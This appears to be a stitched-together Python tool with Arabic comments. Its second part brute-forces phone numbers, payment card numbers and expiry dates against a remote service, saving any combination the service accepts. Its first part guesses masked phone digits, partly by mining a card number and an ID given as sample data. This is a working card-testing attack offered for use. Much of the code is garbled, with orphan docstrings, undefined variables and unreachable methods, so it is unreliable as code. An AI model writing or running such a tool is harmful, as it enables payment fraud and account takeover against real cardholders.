import itertools
import string
import time

class BruteForceGuesser:
    """أداة تخمين البيانات بقوة غاشمة"""
    
    def __init__(self, target):
        self.target = target
        self.attempts = 0
        self.start_time = None
    
    def guess_pattern(self, pattern, target=None):
        """
        تخمين نمط مع أرقام/أحرف مفقودة (*)
        
        Args:
 pattern: النمط مثل "07******20"
            target: الهدف المراد البحث عنه
        """
        self.start_time = time.time()
        self.attempts = 0
        
        # عد عدد النجوم
        star_count = pattern.count('*')
        
        print(f"🔍 تخمين النمط: {pattern}")
        print(f"⭐ عدد الأرقام المفقودة: {star_count}")
        print(f"📊 عدد الاحتمالات: {10**star_count:,}")
        print(f"{'=' * 60}\n")
        
        # توليد جميع الاحتمالات
        for combo in itertools.product(string.digits, repeat=star_count):
            result = pattern
            combo_str = ''.join(combo)
            
            for digit in combo_str:
                result = result.replace('*', digit, 1)
            
            self.attempts += 1
            
            if target is None or result == target:
                if target is None:
                    print(f"✅ النتيجة: {result}")
                else:
                    elapsed = time.time() - self.start_time
                    print(f"\n{'=' * 60}")
                    print(f"✅ تم العثور على النتيجة: {result}")
                    print(f"📊 عدد المحاولات: {self.attempts:,}")
                    print(f"⏱️  الوقت: {elapsed:.4f} ثانية")
                    print(f"{'=' * 60}\n")
                    return result
            
            if self.attempts % 100 == 0:
                print(f"   ✓ المحاولات: {self.attempts:,}")
        
        return None
    
    def guess_from_list(self, pattern, number_list):
        """
        البحث عن رقم من قائمة يطابق النمط
        
        Args:
            pattern: النمط مثل "07****20"
            number_list: قائمة الأرقام
        """
        star_count = pattern.count('*')
        
        print(f"🔍 البحث عن رقم يطابق النمط: {pattern}")
        print(f"📋 عدد الأرقام المراد فحصها: {len(number_list)}")
        print(f"⭐ عدد النجوم (الأرقام المفقودة): {star_count}")
        print(f"{'=' * 60}\n")
        
        for number in number_list:
            # إنشاء الرقم الكامل بإدراج الأرقام في النمط
            if len(str(number)) == star_count:
                full_number = pattern
                for digit in str(number):
                    full_number = full_number.replace('*', digit, 1)
                
                print(f"✅ وجدت: {full_number}")
                print(f"📊 الأرقام المفقودة كانت: {number}")
                print(f"📱 الرقم الكامل (10 أرقام): {full_number}")
                print(f"{'=' * 60}\n")
                return full_number
        
        return None
    
    def analyze_with_id(self, id_code, card_number, pattern):
        """
        تحليل شامل مع استخدام ID والبطاقة والنمط
        """
        card_clean = card_number.replace(' ', '')
        star_count = pattern.count('*')
        prefix = pattern[:pattern.find('*')]  # 07
        suffix = pattern[pattern.rfind('*')+1:]  # 20
        
        print(f"\n🔐 تحليل شامل مع ID والبطاقة والنمط")
        print(f"{'=' * 70}\n")
        print(f"🆔 ID: {id_code}")
        print(f"💳 رقم البطاقة: {card_number}")
        print(f"🔐 النمط المخفي: {pattern}\n")
        print(f"{'=' * 70}\n")
        
        # تحليل البطاقة
        print(f"📊 تحليل رقم البطاقة:")
        print(f"   الرقم الكامل: {card_clean}")
        print(f"   الطول: {len(card_clean)} أرقام\n")
        
        # البحث عن البادئة 07
        print(f"🔍 البحث عن البادئة '{prefix}':")
        if prefix in card_clean:
            pos_prefix = card_clean.find(prefix)
            print(f"   ✅ وجدت في الموضع {pos_prefix}")
            
            # استخراج الأرقام بعد البادئة
            after_prefix = card_clean[pos_prefix + len(prefix):]
            print(f"   الأرقام بعد '{prefix}': {after_prefix}")
            
            # استخراج 6 أرقام
            if len(after_prefix) >= star_count:
                six_digits = after_prefix[:star_count]
                remaining = after_prefix[star_count:]
                
                print(f"\n🎯 الأرقام الـ {star_count} التالية: {six_digits}")
                print(f"   الأرقام المتبقية: {remaining}\n")
                
                # التحقق من النهاية
                print(f"🔍 البحث عن النهاية '{suffix}':")
                if suffix in card_clean:
                    print(f"   ✅ وجدت '{suffix}' في البطاقة")
                else:
                    print(f"   ⚠️  النهاية '{suffix}' غير موجودة مباشرة في البطاقة")
                
                # بناء الرقم الكامل المتوقع
                predicted_number = f"{prefix}{six_digits}{suffix}"
                print(f"\n📞 الرقم الهاتفي المتوقع: {predicted_number}")
                print(f"{'=' * 70}\n")
                
                # تحليل ID
                print(f"🔎 تحليل ID:")
                print(f"   طول ID: {len(id_code)}")
                print(f"   أول 5 أحرف: {id_code[:5]}")
                print(f"   آخر 5 أحرف: {id_code[-5:]}\n")
                
                # البحث عن أجزاء من البطاقة في ID
                print(f"🔍 البحث عن أجزاء البطاقة في ID:")
                parts = card_number.split()
                for part in parts:
                    if part in id_code:
                        print(f"   ✅ وجدت '{part}' في ID")
                    else:
                        print(f"   ❌ '{part}' غير موجودة في ID")
                
                print(f"\n{'=' * 70}\n")
                
                # النتيجة النهائية
                print(f"✅ النتيجة النهائية:")
                print(f"   {'─' * 68}")
                print(f"   🔑 الأرقام المفقودة (النجوم الـ 6): {six_digits}")
                print(f"   📞 الرقم الهاتفي الكامل: {predicted_number}")
                print(f"   {'─' * 68}\n")
                
                return {
                    "missing_digits": six_digits,
                    "full_number": predicted_number,
                    "position": pos_prefix
                }
        else:
            print(f"   ❌ لم تُعثر البادئة '{prefix}' في البطاقة")
        
        return None
        """
        تحليل جميع الأنماط المحتملة في رقم البطاقة
        """
        card_clean = card_number.replace(' ', '')
        parts = card_number.split()
        
        print(f"🔬 تحليل تفصيلي لرقم البطاقة")
        print(f"{'=' * 60}\n")
        print(f"💳 رقم البطاقة الأصلي: {card_number}")
        print(f"🔢 رقم البطاقة بدون مسافات: {card_clean}\n")
        
        # تحليل الأجزاء
        print(f"📋 تحليل الأجزاء:")
        for i, part in enumerate(parts):
            print(f"   الجزء {i+1}: {part} ({len(part)} أرقام)")
        
        print(f"\n📊 التحليل الكامل:")
        print(f"   إجمالي الأرقام: {len(card_clean)}")
        print(f"   عدد الأجزاء: {len(parts)}\n")
        
        # البحث عن البادئة 07
        print(f"🔍 البحث عن البادئة '07':")
        if '07' in card_clean:
            pos = card_clean.find('07')
            print(f"   ✅ وجدت في الموضع {pos}")
            print(f"   السياق: ...{card_clean[max(0,pos-2):pos+8]}...")
            
            # الأرقام بعد 07
            after_07 = card_clean[pos+2:]
            print(f"\n📍 الأرقام بعد '07': {after_07}")
            print(f"   العدد: {len(after_07)} أرقام")
            
            # إذا أخذنا 6 أرقام بعد 07
            if len(after_07) >= 6:
                next_6 = after_07[:6]
                print(f"\n🎯 أول 6 أرقام بعد '07': {next_6}")
                print(f"   الأرقام المتبقية: {after_07[6:]}")
        else:
            print(f"   ❌ لم تُعثر")
        
        # البحث عن النهاية 20
        print(f"\n🔍 البحث عن النهاية '20':")
        if '20' in card_clean:
            positions = []
            start = 0
            while True:
                pos = card_clean.find('20', start)
                if pos == -1:
                    break
                positions.append(pos)
                start = pos + 1
            
            if positions:
                print(f"   ✅ وجدت في المواضع: {positions}")
                for pos in positions:
                    print(f"      - الموضع {pos}: ...{card_clean[max(0,pos-3):min(len(card_clean),pos+5)]}...")
            else:
                print(f"   ❌ لم تُعثر")
        else:
            print(f"   ❌ لم تُعثر")
        
        # محاولة بناء النمط من الأرقام الفعلية
        print(f"\n🔮 محاولة بناء النمط:")
        if '07' in card_clean:
            pos_07 = card_clean.find('07')
            after = card_clean[pos_07+2:]
            
            # خذ أول 8 أرقام بعد 07
            if len(after) >= 8:
                segment = after[:8]
                print(f"   القطعة: {segment}")
                print(f"   👉 النمط المحتمل: 07{segment}") 
                
                # أول 6 أرقام
                print(f"\n💡 التوقع:")
                print(f"   البادئة: 07")
                print(f"   الأرقام الـ 6 المفقودة (النجوم): {segment[:6]}")
                print(f"   النهاية: {segment[6:8]}")
                print(f"   الرقم الكامل المتوقع: 07{segment[:6]}{segment[6:8]}")
                return f"{segment[:6]}"
        
        return None
    
    def decrypt_pattern(self, card_number, pattern):
        """
        فك تشفير النمط باستخدام أرقام البطاقة
        """
        card_clean = card_number.replace(' ', '')
        star_count = pattern.count('*')
        prefix = pattern[:pattern.find('*')]
        suffix = pattern[pattern.rfind('*')+1:]
        
        print(f"\n🔐 فك تشفير النمط: {pattern}\n")
        print(f"{'=' * 60}\n")
        
        # البحث عن البادئة
        if prefix in card_clean:
            prefix_pos = card_clean.find(prefix)
            print(f"📍 وجدت البادئة '{prefix}' في الموضع {prefix_pos}")
            
            # استخراج 6 أرقام بعد البادئة
            extracted = card_clean[prefix_pos + len(prefix):prefix_pos + len(prefix) + star_count]
            
            print(f"🔑 الأرقام المفقودة (الـ {star_count}): {extracted}")
            print(f"📞 الرقم الكامل المتوقع: {prefix}{extracted}{suffix}")
            print(f"\n{'=' * 60}\n")
            
            return extracted
        
        return None
        """
        البحث عن نمط موزع في أجزاء رقم البطاقة
        
        Args:
            card_number: رقم البطاقة (قد يحتوي على مسافات)
            pattern: النمط مثل "07******20"
        """
        # إزالة المسافات
        card_clean = card_number.replace(' ', '')
        parts = card_number.split()
        
        # استخراج أجزاء النمط
        star_count = pattern.count('*')
        prefix = pattern[:pattern.find('*')]  # 07
        suffix = pattern[pattern.rfind('*')+1:]  # 20
        
        print(f"🔍 البحث عن نمط موزع في البطاقة")
        print(f"💳 رقم البطاقة: {card_number}")
        print(f"🔐 النمط: {pattern}")
        print(f"{'=' * 60}\n")
        
        # البحث الأول: في الرقم الكامل بدون مسافات
        print(f"📍 البحث 1: في الرقم الكامل '{card_clean}'")
        for i in range(len(card_clean) - len(pattern) + 1):
            if card_clean[i:i+len(prefix)] == prefix:
                middle_end = i + len(prefix) + star_count
                if middle_end + len(suffix) <= len(card_clean):
                    if card_clean[middle_end:middle_end+len(suffix)] == suffix:
                        missing = card_clean[i+len(prefix):middle_end]
                        print(f"   ✅ وجدت: {card_clean[i:middle_end+len(suffix)]}")
                        print(f"   🔑 الأرقام المفقودة: {missing}\n")
                        return missing
        
        print(f"   ❌ لم يتم العثور\n")
        
        # البحث الثاني: استخراج الأرقام من كل أرقام البطاقة
        print(f"📍 البحث 2: استخراج الأرقام من أجزاء البطاقة")
        for part in parts:
            print(f"   جزء: {part}")
        
        print(f"\n📍 البحث 3: هل يكون النمط مشفراً بطريقة أخرى؟")
        
        # محاولة فك التشفير البسيط
        print(f"   البادئة '07' موجودة في البطاقة: {prefix in card_clean}")
        print(f"   النهاية '20' موجودة في البطاقة: {suffix in card_clean}")
        
        # البحث عن البادئة والنهاية بشكل منفصل
        if prefix in card_clean and suffix in card_clean:
            prefix_pos = card_clean.find(prefix)
            suffix_pos = card_clean.find(suffix)
            
            print(f"\n   📌 موضع البادئة '07': {prefix_pos}")
            print(f"   📌 موضع النهاية '20': {suffix_pos}")
            
            if suffix_pos > prefix_pos + len(prefix):
                between = card_clean[prefix_pos+len(prefix):suffix_pos]
                print(f"\n   🔍 الأرقام بين '07' و '20': {between}")
                print(f"   📊 عدد الأرقام: {len(between)}")
                
                if len(between) == star_count:
                    print(f"\n   ✅ وجدت النمط!")
                    print(f"   🔑 الأرقام المفقودة: {between}")
                    return between
        
        return None
        """تخمين رقم"""
        self.start_time = time.time()
        self.attempts = 0
        target_num = int(self.target) if not isinstance(self.target, int) else self.target
        
        print(f"🔢 بدء تخمين الرقم...")
        print(f"📊 النطاق: {min_val} إلى {max_val}")
        print(f"{'=' * 60}\n")
        
        for num in range(min_val, max_val + 1):
            self.attempts += 1
            
            if num == target_num:
                elapsed = time.time() - self.start_time
                print(f"\n{'=' * 60}")
                print(f"✅ تم العثور على النتيجة: {num}")
                print(f"📊 عدد المحاولات: {self.attempts:,}")
                print(f"⏱️  الوقت المستغرق: {elapsed:.4f} ثانية")
                print(f"🚀 سرعة المحاولات: {self.attempts/elapsed:,.0f} محاولة/ثانية")
                print(f"{'=' * 60}\n")
                return num
            
            if self.attempts % 1000 == 0:
                print(f"   ✓ جاري الفحص... محاولات: {self.attempts:,}")
        
        print("❌ لم يتم العثور على الرقم!")
        return None


# فحص التنبؤات مع ID والبطاقة والنمط
if __name__ == "__main__":
    id_code = "282248417T6Sq7TPSwsduUtXJIvX"
    card_number = "6280 7030 5485 6791"
    pattern = "07******20"
    
    guesser = BruteForceGuesser(None)
    result = guesser.analyze_with_id(id_code, card_number, pattern)

if __name__ == "__main__":
    start()


from .request_sender import send_request
from .parser import is_success
from .utils import generate_from_pattern, generate_expiry_date, format_phone, format_card

# الأنماط الافتراضية (يمكن تعديلها)
PHONE_PATTERN = "055******"  # مثال: 055000000 إلى 055999999
CARD_PATTERN = "1234567890123456"  # أو يمكن استخدام نمط مثل "1234****5678"
EXPIRY_PATTERN = "**/**"  # جميع التواريخ من 01/25 إلى 12/30

def test_single_request(phone, card, expiry, debug=True):
    """
    اختبار طلب واحد مع معلومات تفصيلية
    """
    print("=" * 70)
    print("اختبار طلب واحد")
    print("=" * 70)
    print(f"Phone: {phone} -> {format_phone(phone)}")
    print(f"Card: {card} -> {format_card(card)}")
    print(f"Expiry: {expiry}")
    print("=" * 70)
    print()
    
    print("Sending request...")
    response_text, error, response_url = send_request(phone, card, expiry, debug=debug)
    
    if error:
        print(f"Error sending request: {error}")
        return False
    
    print("Response received")
    if response_url:
        print(f"Response URL: {response_url}")
    print()
    
    # التحقق من النجاح مع معلومات تفصيلية
    print("Analyzing response...")
    success = is_success(response_text, debug=debug)
    
    print()
    if success:
        print("=" * 70)
        print(">>> النتيجة: البيانات صحيحة! <<<")
        print("=" * 70)
    else:
        print("=" * 70)
        print(">>> النتيجة: البيانات غير صحيحة <<<")
        print("=" * 70)
    
    return success

def start(phone_pattern=None, card_pattern=None, expiry_pattern=None, debug=False):
    """
    بدء عملية التخمين
    
    Args:
        phone_pattern: نمط رقم الهاتف (مثل "055******")
        card_pattern: نمط رقم البطاقة (مثل "1234****5678")
        expiry_pattern: نمط التاريخ (مثل "**/**" أو "01/*")
        debug: عرض معلومات تفصيلية
    """
    # استخدام الأنماط المحددة أو الافتراضية
    phone_pattern = phone_pattern or PHONE_PATTERN
    card_pattern = card_pattern or CARD_PATTERN
    expiry_pattern = expiry_pattern or EXPIRY_PATTERN
    
    print("=" * 70)
    print("Starting brute force...")
    print("=" * 70)
    print(f"Phone pattern: {phone_pattern}")
    print(f"Card pattern: {card_pattern}")
    print(f"Expiry pattern: {expiry_pattern}")
    print("=" * 70)
    print()
    
    # توليد جميع القيم الممكنة مع رسائل تقدم
    print("Generating combinations...")
    print("  - Generating phone numbers...", end="", flush=True)
    phone_values = list(generate_from_pattern(phone_pattern))
    print(f" Done ({len(phone_values):,} numbers)")
    
    print("  - Generating card numbers...", end="", flush=True)
    card_values = list(generate_from_pattern(card_pattern))
    print(f" Done ({len(card_values):,} numbers)")
    
    print("  - Generating expiry dates...", end="", flush=True)
    expiry_values = list(generate_expiry_date(expiry_pattern))
    print(f" Done ({len(expiry_values):,} dates)")
    
    total_combinations = len(phone_values) * len(card_values) * len(expiry_values)
    print()
    print(f"Total combinations: {total_combinations:,}")
    print(f"   - Phone numbers: {len(phone_values):,}")
    print(f"   - Card numbers: {len(card_values):,}")
    print(f"   - Expiry dates: {len(expiry_values):,}")
    print("=" * 70)
    print()
    
    attempt = 0
    for phone in phone_values:
        for card in card_values:
            for expiry in expiry_values:
                attempt += 1
                phone_display = format_phone(phone)
                card_display = format_card(card)
                print(f"[{attempt}/{total_combinations}] Trying: {phone_display} | {card_display} | {expiry}")
                
                response_text, error, response_url = send_request(phone, card, expiry)
                
                if error:
                    print(f"⚠️ {error}")
                    continue
                
                # استخدام debug فقط للمحاولات الأولى أو عند الطلب
                is_debug = debug and attempt <= 3
                success = is_success(response_text, debug=is_debug)
                
                if success:
                    print()
                    print("=" * 70)
                    print(">>> FOUND VALID DATA! <<<")
                    print("=" * 70)
                    print(f"Phone: {phone} ({phone_display})")
                    print(f"Card: {card} ({card_display})")
                    print(f"Expiry: {expiry}")
                    print("=" * 70)
                    
                    # حفظ النتيجة
                    result = f"Phone: {phone} ({phone_display})\nCard: {card} ({card_display})\nExpiry: {expiry}\n"
                    with open("result.txt", "w", encoding="utf-8") as f:
                        f.write(result)
                    
                    print("تم حفظ النتيجة في result.txt")
                    return
                
                if is_debug:
                    print()
    
    print()
    print("=" * 70)
    print("لم يتم العثور على بيانات صحيحة")
    print("=" * 70)

if __name__ == "__main__":
    start()
